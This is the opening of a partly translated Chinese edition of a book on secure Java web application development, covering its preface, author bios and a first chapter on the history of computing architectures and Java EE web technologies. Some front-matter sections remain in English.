# Web 应用开发的 Java 安全





## 前言

当今，信息安全是任何企业的重要考量。组织的数据是其生命线，必须抵御众多威胁而保持安全。网上银行、电子商务和社交网络等概念已不再是流行语，而是已成为我们日常生活不可或缺的一部分。企业已利用 Web 应用程序和云的力量，带来新的业务方式，并触达全球客户。

然而，正如弗朗西斯·培根爵士恰当地指出的，“繁荣并非没有恐惧和厌恶。”尽管 Web 应用程序带来了巨大的回报，但它们也使公司面临攻击者的威胁，这些攻击者不断寻求利用易受攻击的应用程序来获取敏感财务数据和用户信息。成功的攻击可能会给组织带来巨大的财务损失和尴尬，因此创建安全的应用程序成为高优先级任务。

《安全 Java：Web 应用程序开发》由 we45 Solutions 的 Abhay Bhargav 和 Altius Inc. 的 Dr. B.V. Kumar 撰写，反映了在 Web 应用程序因持续攻击而易受攻击的世界中安全的重要性。他们提供了确凿证据，说明 Web 应用程序必须既安全又安全地部署，以及使用 Java 平台开发和部署的 Web 应用程序如何得到最佳保护。本书还对应用程序开发过程的安全方面提供了深入的见解，重点关注身份验证、访问控制、加密、日志记录以及使用 Java 平台的安全编码实践等关键主题。

鉴于 Java 是全球企业应用程序开发的首选平台，本书通过彻底且清晰地概述如此关键平台的安全要求，填补了一个亟需的空白。我深信，这项工作将对包括 Java 开发人员、架构师和学生在内的广大读者群证明是非常宝贵的。

Kris Gopalakrishnan, Infosys Technologies Ltd. 首席执行官

## 序言

《安全 Java：Web 应用程序开发》源于我们关于 Web 应用程序开发现状及 Web 应用程序安全的一次随意讨论。Web 应用程序安全已成为行业的重要关键词，其重要性在全球日益提升。当我们在互联网和其他来源中搜寻关于 Java Web 应用程序安全的信息时，未能找到一本全面概括使用 Java 编程环境进行 Web 开发的安全要求的著作。大多数关于 Java 的安全图书通常侧重于加密和访问控制，而忽略了安全编码实践、日志记录、安全合规要求和 Web 应用程序风险评估等关键方面。我们决定将精力集中在填补这一空白，以图书形式提供关于如何使用 Java 构建安全 Web 应用程序的有用信息。本书的最初步骤因此在办公室白板上形成，我们在那里构思了一个对架构师、开发人员和安全专业人员最有意义的目录。Web 应用程序的安全最好从其创立之初就建立。鉴于此事实，我们决定提供 Web 应用程序安全的全面视图，通过详细描述从创立之初到应用程序接受安全测试的应用程序开发过程，来促进对该主题的有效理解。

## USP—独特安全主张

本书全面深入地阐述了从创立之初到开发和测试过程的安全 Web 应用程序开发。本书是唯一一本涵盖 Web 应用程序安全风险评估、威胁建模以及将这些概念集成到安全 SDLC 过程中以从创立之初开发安全 Web 应用程序等重要概念的著作。我们认为，Web 应用程序安全概念和实践最好通过在 Web 应用程序安全的不同方面引用适当的轶事和案例研究来吸收。因此，我们收录了一些与 Web 应用程序安全多个方面相关的轶事和事件。我们还收录了一个面临 Web 应用程序安全挑战的假设性电子商务公司的案例研究。我们认为，这种方法为将安全性构建到 Web 应用程序中提供了实用的视角。本书包含了关于身份验证和授权、访问控制、加密、日志记录以及 Web 应用程序开发的安全编码实践的详细实施指南和最佳实践。我们还讨论了一些最新和最出色的应用



exploits and vulnerabilities and have discussed several options and protection mechanisms that secure the Web application against these multifarious threats.

Additionally, we have endeavored to provide guidance on Web application security measures to meet security compliance requirements like PCI-DSS, PA-DSS, HIPAA, GLBA, and so on. The appendix on Web application security requirements for PCI aims at promulgating PCI requirements for Web application developers and architects.

Web application security testing is usually limited to books focused on hacking and exploits. In this book, we have included some of the testing techniques that can be used by developers and application testing professionals to test a Web application for security. We have also highlighted the use of some state-of-the-art tools and techniques to perform Web application security testing.

## 谁应该阅读本书？

This book is aimed at reaching out to a variety of audiences. This book will be useful for professionals engaged in the process of developing, architecting, learning, or assessing Web applications.

Java developers, architects, and project managers who are developing Web and enterprise projects with the Java programming language will benefit immensely from this book. Developers, architects, and project managers will be able to learn some of the intricacies of Web application security for Java and apply these lessons in architecting and developing secure Java Web applications. We have delved into critical aspects of Web application security from inception of the application to its development and testing. We believe that if these processes were diligently applied, Web application development would be a far more secure and streamlined process.

This book will also be useful for security and risk professionals who assess and/or evaluate the security of a Web application. They will be exposed to the intricacies of Web application security and will be able to evaluate the security practices of a Web application effectively after reading this book.

In colleges and IT schools, students are not taught some of these security practices in their formative years. This lack of awareness permeates their practices when they are developing public Web applications for mission-critical environments later in their lives. Students of computer science and technology, who are in the process of learning Web application development, will benefit from the conceptual aspects of Web application security that have been advocated in this book. Apart from learning security best practices for Web applications, they will also learn about some of the typical Web application vulnerabilities and exploits and understand, in detail, the adverse consequences caused by these vulnerabilities and flawed coding practices.

## 如何阅读本书

This book is organized into four parts. Part I of the book provides a view of the growing footprint of Web applications over the world and meshes that with an understanding of information security and its important concepts. This section also explores, at a high level, Web application security. The overview establishes the need for Web application security, explores some of the security incidents in the Web application domain, and explores some of the key challenges faced by organizations in securing Web applications.

Part II of this book explores the foundations of a secure Web application, through the process of risk management. Although this aspect of Web application development is critical, it is rarely propounded in many of the books on Web application security. We have introduced the concept of Web application risk assessment, where we identify the risks to critical information assets, stored, processed, and transmitted by the Web application through a structured process involving asset identification and threat modeling, among others. The outcome of the risk assessment process is then used to develop a Secure Software Development Life Cycle (Secure-SDLC). We have also explored some of the ways in which the secure SDLC can be developed with security compliance requirements like PCI in mind. Moreover, this part introduces a case study that discusses the secure Web application requirements of an e-commerce application.

Part III dives deeply into tactical Web application security development with Java EE. Each chapter in this part explores a different facet of Web application security, various attack possibilities with Web applications, and the protection implementation using Enterprise Java. We have also probed some of the specific security compliance requirements of the PCI, HIPAA, and other compliance standards for each of the Web application security topics like access control, cryptography, logging, and so on. We provide a great deal of insight into the development requirements for a secure access control system for Java Web applications. We detail some of the best practices used for access control systems and implementation practices with Java. A great deal of attention has been given to cryptography for Web applications. Several facets of cryptography have been explored, along with some of the common algorithms; in addition, the best practices for key management and implementation of cryptography in Java Web applications have been advocated. Secure coding is one of the most important aspects of Web application security. We have dedicated a significant chunk of this part to secure coding practices for Java including input validation, output encoding, and database querying strategies to prevent script and SQL injection attacks. Logging is an important but oft-ignored practice for Web application security. Logging and log management for security have been given a great emphasis in this book, as we have explored some of the best practices for security logging and its implementation with Java.

Part IV of the book deals extensively with security testing Web applications. We have highlighted some of the typical tests that can be performed against Web applications to test for Web application vulnerabilities like cross-site scripting, SQL injection, session flaws, access control flaws, and so on. Special attention has been paid to the use of tools like reconnaissance tools and Web interception proxies to hack Web applications.

An appendix on the PCI Standards and the application of Web application security to each of the relevant requirements of the standard has been included. This is aimed at the several application developers who experience significant challenges while developing Web applications for a PCI environment.

Our research was a culmination of several sources across the Internet, books, journals, and our own experience and expertise on this subject. We have referred to a wealth of materials from java.sun.com and OWASP (Open Web Application Security Project) and from several other articles and blogs to compile this volume. We have also drawn several pointers from our own tech-talks and workshops at various conferences like the OWASP AppSec. We have presented a new perspective on Web application risk assessment as opposed to the concept of only threat modeling, as most Web application security resources discuss in general.

## 致谢

I would like to thank my family—my father, S. K. Nagachandra; my mother, Padmini; and my brothers, Amit and Aneesh for their support for all my endeavors including this book. Their support has been a key driver for me in all my efforts both personal and professional. I would like to acknowledge the creators of Burp Suite, the Web application interception proxy, for allowing us to use their Burp Suite Professional for this book. I would like to thank Mrs. Deepa Jagadish of Taylor & Francis India for encouraging us to write this book.

Abhay Bhargav

I would like to sincerely acknowledge and thank Sujatha, my wife, for supporting this activity during the last two years of its conception through its publication. Nayana Kumar, my daughter, and Govind Kashyap, my son, have encouraged and helped me with quite a few little things during the course of writing this book. Thanks are also due to my good friend and artist, Samson Thenela, a consultant at Neudesic India, who helped me, initially, with the cover page artwork modification in making the duke hold the sword. I would also like to acknowledge the artists of the Godzilla Image of the Java Duke available at https://duke.dev.java.net/images/index.html under the BSD License. I would like to thank Mr. Ashwin Rao of Sun Microsystems (now in Oracle) for all his support with this book.

B. V. Kumar

Special thanks are due to John Wyszalek and his team at CRC Press, Taylor & Francis Group, who helped us with reviewing and editorial support. Also, we sincerely acknowledge David Fausel, Andrea Demby, and her production team at the Taylor & Francis Group for efficiently managing the production activity of our book.





## 关于作者

**阿拜·巴尔加夫** 是 we45 Solutions India Pvt. Ltd.（一家信息安全解决方案公司）的创始人兼 CTO。作为 we45 的 CTO，他的主要职责是为 we45 多样化的客户群提供信息安全咨询解决方案。他还负责监督 we45 的信息安全研究和应用开发活动。他曾为银行、软件开发、零售、电信和法律等多个领域的企业进行安全评估。此前，他曾是支付卡行业的安全评估员，并主导过多次支付卡行业合规性安全评估。

他专注于 Web 应用程序安全，并为各种企业以及政府/准政府机构进行了大量安全测试和咨询项目。他还拥有安全代码审查、漏洞评估和渗透测试经验。他曾为来自不同行业的大小客户参与过多次此类评估。

Abhay 是行业活动的常客演讲者。他在纽约的 OWASP（开放 Web 应用安全项目）AppSec Conference 上发表过演讲。他是 2008 年 12 月孟买 PCI Summit、Business Technology Summit 以及印度工业联合会（CII）组织的活动等知名行业活动的常客演讲者。他还是一名培训师，主持过多场关于信息安全主题的公开研讨会，包括 PCI、PA-DSS、Web 应用程序安全和风险评估。

除了职业兴趣之外，Abhay 还是一位受过训练的卡纳提克古典长笛演奏家和歌手。他也是一位剧作家，有一部英文喜剧剧作列名于他的写作成果中。他积极撰写博客，并维护一个信息安全博客。他每周为一家领先日报撰写关于农村青年计算机教育的文章。

**B. V. 库马尔，博士**，目前是 Altius Inc. 的董事，拥有 IIT Kanpur 的 MTech 学位和 IIT Kharagpur 的 Ph.D. 学位。他在信息技术领域拥有 20 多年的经验，涉及不同层级和组织，如 ComputerVision Corporation（新加坡）、Parametric Technologies（韩国首尔）、Sun Microsystems（印度）和 Infosys。在加入 Altius 之前，Kumar 博士曾是 Cognizant Technology Solutions 的董事兼首席架构师，负责 IP 创建、技术布道、品牌和项目支持以及 Cognizant 的新举措等研发活动。Kumar 博士从事企业技术工作已超过 8 年，专注于新的企业 Java 和 Web 服务技术。

作为 Altius Inc. 的董事，Kumar 博士负责管理 IP 和资产创建、技术品牌和布道、社区发展、项目支持，并为企业客户提供教育服务。Kumar 博士在 IT 领域申请了两项专利，并在国际期刊和会议上发表了许多技术论文。他合著了《Web Services—An Introduction》（ISBN 0070593787）、《J2EE Architecture》（ISBN 007059936X）以及最近的《Implementing SOA Using Java EE》（ISBN 0321492153）。

## 概览 I

## 第 1 章

## 互联网现象

互联网和万维网的出现，在企业开展业务的方式上引发了一场范式转变。这一新范式创造了丰富的机遇和新市场，但也在业务安全相关方面带来了意想不到的担忧、问题和挑战。因此，企业正处于一种变动状态，它们不仅应利用并维持新的商业模式，还应加强自身防御，以应对新商业媒介带来的安全威胁及相关问题。企业的新业务要求足以推动其投资于信息技术安全方面的创新。此类进展正在递归地将企业推向新的商业挑战。

### 1.1 互联网和万维网的演进

计算机的出现以及相关硬件、软件和通信技术的演进，在短短几十年内以深刻的方式影响了商业。企业、政府部门、教育机构、中小企业（SMB）乃至许多专业人士都在互联网上拥有业务存在，且互联网和万维网上的交易量稳步增长。从计算机出现到互联网和万维网的到来，硬件、软件和通信领域出现了若干信息技术（IT）相关的发明和创新，这些发明和创新以深刻的方式影响了我们所有人。这些创新在中间时间段留下了一些清晰的界限，这些界限被称为 _时代_。这段时期可大致分为四个时代——大型机时代、客户端/服务器时代、分布式计算时代和互联网及万维网时代。

#### 1.1.1 大型机时代

##### 1.1.1.1 初期大型机系统

计算机历史上的这一初期时代显示了大型机计算机的主导地位。这些大型机计算机统治了世界相当长的一段时间。它们体积庞大、价格昂贵，只有极少数机构负担得起——政府、顶尖教育和研究机构以及少数大型企业。这些大型机的架构简单、单层，体积巨大，安装和与其他系统连接需要占用大量空间。

大型机计算机连接了许多输入/输出（I/O）单元和外围设备。初期大型机系统配备了卡片/磁带阅读器外围设备和打印机作为系统的 I/O 单元。程序员需要通过打孔卡创建程序，程序的每一行都在单独一张卡上，然后将一组卡按正确顺序提交给卡读卡器，以提交程序进行编译和运行。程序编译后，可作为“批处理作业”提交处理。批处理作业排队执行后，程序的输出通常以文本/数值格式打印输出。

引入基于文本的终端（有时今天被称为“哑终端”）改善了与大型机系统的 I/O 交互性。然而，这些终端仅充当用户与大型机处理系统之间的通信通道。大型机的输出以文本或数值格式发送回这些终端。此类系统的架构被称为集中式模型。随着该时代技术的进步，较新的外围设备（如缓冲磁带和其他磁性媒体）开始提升大型机系统的用户友好性。典型的大型机架构可能如图 1.1 所示。

![](img/4d951c3c967f8c3f7a0523f47e4e9ee6_30_0.png)

图 1.1 大型机架构。

大型机系统由一个核心处理单元组成，配备主内存用于处理，以及一个辅助内存单元用于存储用户的程序或应用程序。终端与大型机系统硬连线，因此在大型机系统的可扩展性和可扩充性方面受到多种限制因素的约束。

在大型机的实用性方面，供应商过去曾提供一组称为子程序的内置程序库，程序员可将其适当用于标准业务/科学应用程序。基于科学的应用程序使用高级数学子程序进行科学计算，而面向业务的程序则使用基本数学子程序以及用于排序、索引等功能的子程序。该时代的大多数大型机系统可以对这些应用程序的多个作业进行简单的顺序批处理和分时处理，但它们无法在硬件或软件处理能力方面进行高级并行处理。

##### 1.1.1.2 当今的大型机系统

尽管计算机和信息技术领域发生了翻天覆地的变化，大型机系统至今仍然存在。世界各地许多大型企业仍将大型机系统作为其核心业务运营的一部分。许多企业保留了大型机系统和软件，作为其核心业务计算系统的一部分，以在采用未来趋势和技术与现有可靠且“不可替代的陈旧系统”之间取得平衡。新一代大型机系统现在能够支持复杂的智能终端，并在硬件和软件两方面执行并行处理。在软件方面，这些系统能够支持可靠且安全地执行大量复杂业务和科学操作的应用程序。这些较新的大型机中的大多数现在都可以与不断变化的动态业务需求所要求的不断发展的新系统和架构集成。

### 1.1.2 客户端/服务器时代

20 世纪 70 年代初期，迷你计算机（称为 *迷你机*）和工作站的出现开始改变商业和科学计算领域的局面。这些系统甚至对全球中小企业以及教育和研究机构都负担得起，因此导致此类系统在全球普及。这些系统的普及，加上对这些系统进行联网的可能性——再加上 Novell Network 的 IPX/SPX、Apple 的 AppleTalk 以及开放系统互连（或 OSI）和 TCP/IP 等计算机通信协议的出现——共同催生了广为人知的客户端/服务器时代。服务器和客户端的性质与功能将在以下各节中简要描述。

##### 1.1.2.1 服务器

在客户端/服务器环境中，服务器程序接收来自一个或多个客户端程序的请求，执行数据检索和数据库更新的逻辑，管理数据完整性，并向客户端请求发送响应。偶尔，该服务器程序还会执行业务逻辑。服务器进程本质上充当引擎，管理服务器端环境中的共享资源，如文件、数据库和打印机。

企业可能需要许多服务器系统来满足业务需求的不同功能。Web 服务器、文件服务器、数据库服务器、打印服务器、FTP 服务器等是企业中常用的一些服务器——通常位于局域网（LAN）、广域网（WAN）或城域网（MAN）环境中。

##### 1.1.2.2 客户端

客户端是一个向服务器进程发送消息的进程，请求服务器执行特定任务（或一组任务）并获取数据/信息。客户端进程设计用于



用于管理用户界面 (UI) 以及应用程序的数据验证部分。此外，许多客户端进程被设计为在将请求转发到服务器进程之前，在客户端上部分或完全执行业务逻辑。客户端进程通过客户端系统上的本地资源（如显示器、键盘、鼠标、触控板等）从用户处收集数据。客户端进程可以使用文本用户界面或图形用户界面 (GUI)。

企业支持多个客户端，客户端可以在 LAN、WAN 或 MAN 环境中连接到多个服务器，以满足特定的业务需求。

##### 1.1.2.3 客户端/服务器架构

在其最简单的表现形式中，客户端/服务器架构表示一个与多个客户端系统联网的服务器系统，如图 1.2 所示。服务器接收来自这些客户端进程的请求，并在针对适当的业务逻辑和数据访问逻辑适当处理请求后，服务器进程进行响应。在更复杂的环境中，大型企业可以支持许多连接到许多客户端系统的服务器系统，适用于 LAN/WAN/MAN 场景。

客户端/服务器架构可以被视为信息技术演进历史中的范式变革。即使在当今语境下，客户端/服务器概念在理解企业业务需求方面仍然非常相关。

20 世纪 80 年代中期个人计算机 (PC) 的出现，标志着客户端/服务器架构历史上的一次革命，因为低成本的 PC 对作为客户端系统的中小企业非常有吸引力，而小型计算机则为这些中小企业的客户端/服务器环境提供了极佳的服务器介质。

#### 1.1.3 分布式计算架构

分布式架构使多台计算机能够联网，并以分布式方式部署服务。它们是客户端/服务器架构的自然且合乎逻辑的演进。

![](img/4d951c3c967f8c3f7a0523f47e4e9ee6_32_0.png)

图 1.2 客户端/服务器架构。

与客户端/服务器环境不同，分布式架构的设计旨在容纳网络中大量系统。这些系统上的操作系统 (OS) 提供了资源共享、打印、终端和文件传输等基本服务。IBM 的系统网络架构 (SNA)、DEC 的分布式网络架构 (DNA) 等，都是分布式架构的示例。

尽管单个供应商提出的架构在孤立运行时表现良好，但当企业需要集成两个或多个此类网络时，就会出现严重问题。对于企业来说，这些网络能够正常通信非常重要，因为大多数企业已在多个供应商的系统上部署了应用程序。这促使了向开放系统的发展，并出现了传输通信协议 (TCP)/互联网协议 (IP) TCP/IP 等通信协议。

分布式架构的发展在应用和服务方面涉及四个重要方面：

- 1. 远程过程调用
- 2. 远程数据库访问
- 3. 分布式事务处理
- 4. 消息传递

远程过程调用 (RPC) 是分布式环境的一种编程模型，该模型有助于在分布式网络上开发服务。同样，远程数据库访问使能够访问远程系统上的数据库。分布式事务处理使应用程序能够在事务环境中执行，以便以可靠的方式交付服务。消息传递是异步通信模式，在实现分布式网络之间的强大集成方面非常有用。

由于 RPC 和消息传递代表了强大的机制，借助这些机制可以实现不同供应商网络之间的集成，因此深入了解这两种机制的更多方面是有价值的。接下来的两个部分将详细讨论 RPC 和消息传递如何帮助在分布式架构上开发服务。

##### 1.1.3.1 远程过程调用

RPC 由 Birrel 和 Nelson 于 20 世纪 80 年代中期提出，并由 Schroeder 和 Burrows 在 20 世纪 80 年代末标准化。RPC 使系统能够在分布式架构环境中进行通信。图 1.3 以图形方式描述了 RPC 模型在分布式环境中的工作原理。不同供应商以不同方式实现了 RPC。

例如，Microsoft、OMG 和 Sun Microsystems 以不同方式实现了 RPC。以下小节简要介绍了这三种实现。

- Microsoft 于 20 世纪 90 年代中期引入了组件对象模型 (COM)。COM 是一种技术，借助该技术可以开发软件组件以集成网络上的应用程序。要构建这些组件，必须遵守规范，以便组件可以互操作。于 20 世纪 90 年代末引入的分布式 COM (DCOM) 使基于网络的组件之间能够进行交互。DCOM 构建在对象 RPC 层之上，而该层又建立在 DEC RPC 之上，以支持远程对象通信。对象链接和嵌入 (OLE)、ActiveX 和 Microsoft 事务服务器 (MTS) 是 Microsoft 的高级技术，构建在 COM 和 DCOM 之上。

![](img/4d951c3c967f8c3f7a0523f47e4e9ee6_34_0.png)

图 1.3 RPC 的简化表示。

- OMG 的公共对象请求代理架构 (CORBA) 是 RPC 的泛化，其中包括对对象和 RPC 原语的若干改进。该架构允许开发可以与其他异构应用程序互操作通信的应用程序和服务。该架构基本上是为实现跨不同硬件平台、操作系统和硬件实现的应用程序可移植性和互操作性而开发的。

- Sun Microsystems 的远程方法调用 (RMI) 是 RPC 的一种实现。该技术于 20 世纪 90 年代末引入。该实现确保 Java 应用程序使用 Java 远程方法协议 (JRMP) 在分布式架构上以互操作的方式进行通信。

##### 1.1.3.2 消息传递

前一节中提到的所有通信都是同步通信。另一方面，消息传递在分布式架构中引入了异步通信。消息传递技术引入了消息服务器，这些服务器可以向应用程序传递消息或从应用程序接收消息。IBM 的 MQSeries 和 Microsoft 的 MSMQ 是消息传递技术实现的两个示例。消息传递技术通常被称为面向消息的中间件 (MOM)。MOM 基本上是一种软件实现，既位于客户端/服务器或分布式系统的客户端，也位于服务器端。这使得客户端/服务器或分布式系统能够使用异步通信进行通信，从而提高了架构的灵活性。

#### 1.1.4 互联网和万维网时代

国防高级研究计划署 (DARPA) 之前称为 ARPA 或高级研究计划署。20 世纪 60 年代末，ARPA 发起了研究，导致分组交换网络（称为 ARPANET）的发展。ARPANET 是为通过网络进行通信而建立的网络链路。它最初于 1969 年 10 月 29 日在加州大学洛杉矶分校和斯坦福研究院之间建立。

到 1969 年 12 月，最初，该网络连接了犹他大学和加州大学圣巴芭拉分校，并很快发展成一个更大的网络。到 1981 年，节点数量增长到约 213 个。ARPANET 构成了我们现在称为互联网的网络之网络的核心。

对当今所知的互联网最重要的贡献之一来自万维网的发明者蒂姆·伯纳斯-李，他于 1989 年 3 月为此提出了第一份提案。他与罗伯特·卡利奥在欧洲核子研究组织 (CERN) 的帮助下，通过互联网实现了 HTTP 客户端和服务器之间的首次成功通信。蒂姆还是超文本标记语言 (HTML) 的作者，HTML 被用作通过互联网进行通信的语言。HTML 通过为标题、段落、列表等文本提供结构语义，提供了一种创建结构化文档的方法。即使在今天，HTML 仍然是 Web 的语言，是所有 Web 页面和 Web 应用程序构建的基础。

互联网工程任务组 (IETF) 是一个庞大的开放国际社区，由关注互联网架构演进和互联网平稳运行的网络设计者、运营商、供应商和研究人员组成。IETF 的目标是通过产生高质量、相关的技术文档，使互联网运行得更好，这些文档影响人们设计、使用和管理互联网的方式。为此，IETF 允许研究人员以请求评论 (RFC) 的形式发表他们的论述，RFC 是由 IETF 发布的备忘录，描述了适用于互联网及互联网连接系统运行的方法、行为、研究或创新。这些 RFC 由广大社区审查，其中一些 RFC 提案作为互联网标准在 IETF 网站上发布。

互联网和万维网的演进，在个人、教育机构、政府部门、军队和企业的交互方式方面带来了根本性变化。事实上，互联网更多地被视为一场革命而非演进，因为它得益于全世界多个组织、公司、学者、研究机构和个人专业人士的贡献而大幅增长。在技术方面，互联网使用 TCP/IP 作为其默认协议。它引入了“浏览器客户端”的概念。图 1.4 显示了典型的 Web 架构。请注意，Web 服务器构成了前端

![](img/4d951c3c967f8c3f7a0523f47e4e9ee6_35_0.png)





Web架构中的应用服务器和数据服务器。基于浏览器的客户端通常通过防火墙和代理服务器连接到Web服务器，这些服务器为Web服务器和应用服务器提供适当的安全性。

在商业方面，互联网对许多组织来说是一大福音。互联网将世界市场带到了组织的门口，使即使是最小的企业或商业模式也能实现全球化。互联网和万维网改变了人们访问和共享信息的方式。它对电子商务（e-commerce）的概念和本质产生了深远影响。电子商务大致可分为三类：企业对企业（B2B）、企业对消费者（B2C）和消费者对消费者（C2C）。以下小节深入探讨了互联网的影响，特别是对B2B和B2C电子商务的影响。

##### 1.1.4.1 B2B 电子商务

企业对企业（B2B）可定义为一个组织与另一个组织之间进行的商业交易。电子数据交换（EDI）是最早实现B2B商业的机制。EDI通过电子方式，基于商定的消息标准，实现了结构化数据从一个计算机系统到另一个计算机系统的传输。EDI帮助以电子格式交换采购订单、发票等商业文档。在互联网时代之前，B2B仅由少数几家大型组织实施，因为EDI昂贵、复杂且容易出错。此外，EDI需要在增值网络（VAN）上实施，这成本高昂。

1995年XML的出现为基于EDI的B2B行业提供了生命支持。基于XML的EDI使企业能够使用不同的EDI消息格式（EDI-XML）与其他组织交换信息，而无需对其内部系统进行大规模更改。

##### 1.1.4.2 B2C 电子商务

企业对消费者（B2C）本质上指商家（组织）与消费者（最终客户）之间进行的商业交易。个人电脑的普及和互联网革命将商店带到了个人的办公桌前。B2C类别的一些示例包括在线购物商城、网上银行、远程教育和股票交易。因此，互联网对企业是一大福音，并见证了此类电子企业不断涌现、更贴近消费者的时代。

#### 1.1.5 Web架构的问题

互联网和Web服务器的组合，一方面取得了巨大成功；另一方面，它们给企业带来了一些关键问题。部分故障和带宽是其中两个重要问题。最初，Web曾饱受部分故障问题的困扰。在某一时期，连接到Web的一个或多个系统发生故障是一种常见现象。同样，用户可用的带宽有限，且应用程序并未设计为提供性能。在为Web架构设计应用程序时，牢记这两点考虑非常重要。

### 1.2 Web应用程序和互联网

有许多语言可用于开发和部署Web应用程序：PERL、Python、Java、Smalltalk，以及C、C++、Fortran、Pascal等Common Gateway Interface（CGI）编程语言。

使用这些编程语言中的任何一种开发的应用程序都在服务器端运行，并响应客户端请求，根据客户端请求生成HTML页面。这些应用程序还可以作为企业应用程序活动的一部分，连接到数据库并执行数据库相关操作，从而进行业务交易。最初，使用基于CGI的语言开发的程序用于创建Web应用程序。

Java以及PERL、Python、ASP和PHP等其他脚本语言的引入改变了Web应用程序的开发和部署方式。所有这些语言都有优缺点，并且各自拥有吸引特定开发者或商业社区的利基功能。另一方面，Java在Web应用程序开发社区中占据了非常重要的份额。全球大量程序员将Java用作创建和部署Web应用程序的首选编程环境。

### 1.3 Java技术在Web应用程序中的作用和重要性

自1995年代中期推出以来，Java技术平台已确立自己为大多数企业和机构创建和部署Web应用程序的首选平台。可以列举许多原因来解释Java语言的流行——它简单、安全、面向对象、健壮、平台独立且多功能。Java在Web上的初始流行可归功于创建和部署小应用程序（applet）的能力——小应用程序是可以在浏览器环境中作为完全独立的应用程序运行的小型应用程序。随着互联网和万维网的普及和增长，不断发展的Java也引入了更新、更好的技术，以满足新市场不断增长的需求——Java平台企业版。没有其他编程语言能与Java社区流程（JCP）对Java和新Java平台企业版的持续开发努力相媲美。

基于Java技术的Web应用程序通常由使用以下一种或多种Java技术创建的一个或多个静态和/或动态HTML页面组成：

- Applet
- Java Servlet
- JavaBeans
- JavaServer Pages (JSP)
- JSP标准标签库（JSTL）
- JavaServer Faces (JSF)
- Java消息服务（JMS）
- Java Mail和JavaBeans激活框架
- Java命名和目录接口（JNDI）
- 其他Java技术

图1.5提供了这些有助于创建Web和企业应用程序的Java技术的高层次视图。

#### 1.3.1 小应用程序

小应用程序是特殊的Java应用程序。小应用程序是使用客户端Web浏览器为客户端提供用户界面，以便通过Web和互联网访问和处理信息的应用程序。与普通Java应用程序不同，小应用程序的生命周期由其运行的浏览器管理和维护。

#### 1.3.2 Java Servlet

Servlet是Java平台企业版的服务器端组件。Servlet是一种特殊的Java类，它扩展了托管通过请求-响应导向编程模型访问的应用程序的服务器的功能。Servlet是为响应任何类型的请求而创建的。然而，它们通常用于扩展Web服务器托管的应用程序。这些应用程序通常被称为Web应用程序。例如，Servlet可用于执行非常简单的任务，例如从在线表单获取文本输入并使用HTML页面和格式将其打印回屏幕。另一方面，另一个Servlet可用于执行更严肃且面向事务的操作，例如将数据持久化到文件或数据库。

![](img/4d951c3c967f8c3f7a0523f47e4e9ee6_38_0.png)

Servlet在服务器端运行，就像一个守护进程。本质上，Servlet是服务器上特定且利基的应用程序，没有自己的UI。Java Servlet扩展允许Web应用程序开发人员创建不同类型的应用程序。`javax.servlet`扩展有助于创建通用请求-响应导向的Servlet，而`javax.servlet.http`扩展提供用于定义请求-响应导向Web应用程序Servlet的类和接口。尽管Servlet可以执行各种工作，但它们最适合Web应用程序操作的“控制”方面。

#### 1.3.3 JavaServer Pages技术

JavaServer Pages（JSP）是Java平台企业版的服务器端组件。JSP技术提供了一种简化、快速的方法来开发动态Web内容的可视化方面。它能够快速开发基于Web的应用程序的“视图”方面，并允许用户将Servlet代码片段直接添加到基于文本的文档中。

JSP本质上是一种基于文本的文档，包含两种类型的文本信息：

- 静态数据，可以用任何基于文本的格式表示，例如HTML、WML或XML
- JSP技术元素，用于确定页面如何构建动态内容

JSP可以简单地将HTML与一个或多个JSP代码片段（或JSP标签）适当地混合在一起，这些文件带有.jsp页面扩展名。

#### 1.3.4 JavaServer Pages标准标签库

JSP标准标签库（JSTL）包含Java平台企业版的服务器端组件。JSTL封装了许多基于JSP技术的应用程序共有的核心功能。JSTL技术有助于为相关企业的整个Web应用程序标准化一组标签。JSTL技术的这种标准化能力允许在任何支持JSTL的JSP容器上部署Web应用程序，并使标签的实现更有可能得到优化。

JSTL技术提供许多标签——用于控制和操作、本地化和国际化、数据库访问等的标签。例如，`iterator`和`conditional`标签有助于处理流程控制，操作标签有助于操作XML文档，国际化标签用于国际化。还有用于使用结构化查询语言（SQL）访问数据库的标签以及用于常用函数的标签。

#### 1.3.5 JavaServer Faces技术

JavaServer Faces（JSF）是Java平台企业版的服务器端组件。JSF技术是一个用于构建健壮Web应用程序的UI框架。JSF技术的主要组件涉及三个方面——GUI的组件框架、用于在各种标记语言和技术中呈现组件的灵活模型，以及用于生成HTML标记的标准渲染工具包。此功能可通过标准Java API和基于XML的配置文件获得。





#### 1.3.6 Java 消息服务

消息传递是指在分布式环境中，两个或多个软件组件或应用程序之间的通信方法。消息传递系统是一种对等网络设施。换句话说，消息传递应用程序可以向任何其他应用程序发送消息并从中接收消息。每个消息传递应用程序都连接到一个消息代理，该代理提供创建、发送、接收和读取消息的设施。Java 技术中的 Java 消息服务 (JMS) API 通过与企业消息传递及其他相关技术相结合，形成了一个用于解决企业业务问题的强大消息传递环境。基于 JMS 的企业消息传递解决方案为整个企业中的业务数据交换提供了可靠、灵活的服务。JMS API 添加了一个通用 API 和提供程序框架，使使用 Java 编程语言开发可移植的基于消息的应用程序成为可能。

#### 1.3.7 JavaMail API 和 JavaBeans 激活框架

基于 Java 的 Web 应用程序可以使用 JavaMail API 发送电子邮件通知，作为企业通信过程的一部分。JavaMail API 分为两部分——应用程序级别和服务级别。应用程序组件使用应用程序级别接口来发送电子邮件，而服务提供程序接口提供相同的服务。服务提供程序实现特定的电子邮件协议，例如 SMTP。Java EE 平台包含带有服务提供程序的 JavaMail 扩展，允许应用程序组件发送电子邮件。

与 JavaMail 扩展结合使用时，可以使用 JavaBeans 激活框架 (JAF) API，该 API 有助于提供标准服务来确定任意数据片段的类型、封装对该数据的访问、发现数据上可用的操作，并基于 JavaBeans 组件架构创建适当的组件以执行相应操作。

#### 1.3.8 Java 命名和目录接口

Java 命名和目录接口 (JNDI) 提供命名和目录功能，使 Web 应用程序能够访问多个命名和目录服务。JNDI 技术本质上为应用程序提供执行标准目录操作的方法。将属性与对象关联以及使用属性搜索对象是其中的一些操作。使用 JNDI，Web 应用程序可以存储和检索任何类型的命名 Java 技术对象，从而允许应用程序与许多旧版应用程序和系统共存。

命名服务为 Java Web 应用程序组件（如应用程序客户端、企业 Bean 和 Web 组件）提供访问 JNDI 命名环境的权限。此环境允许 Java Web 开发人员在不访问或更改组件源代码的情况下自定义组件。容器提供程序实现组件的环境，并将其作为 JNDI 命名上下文提供给组件。

#### 1.3.9 其他

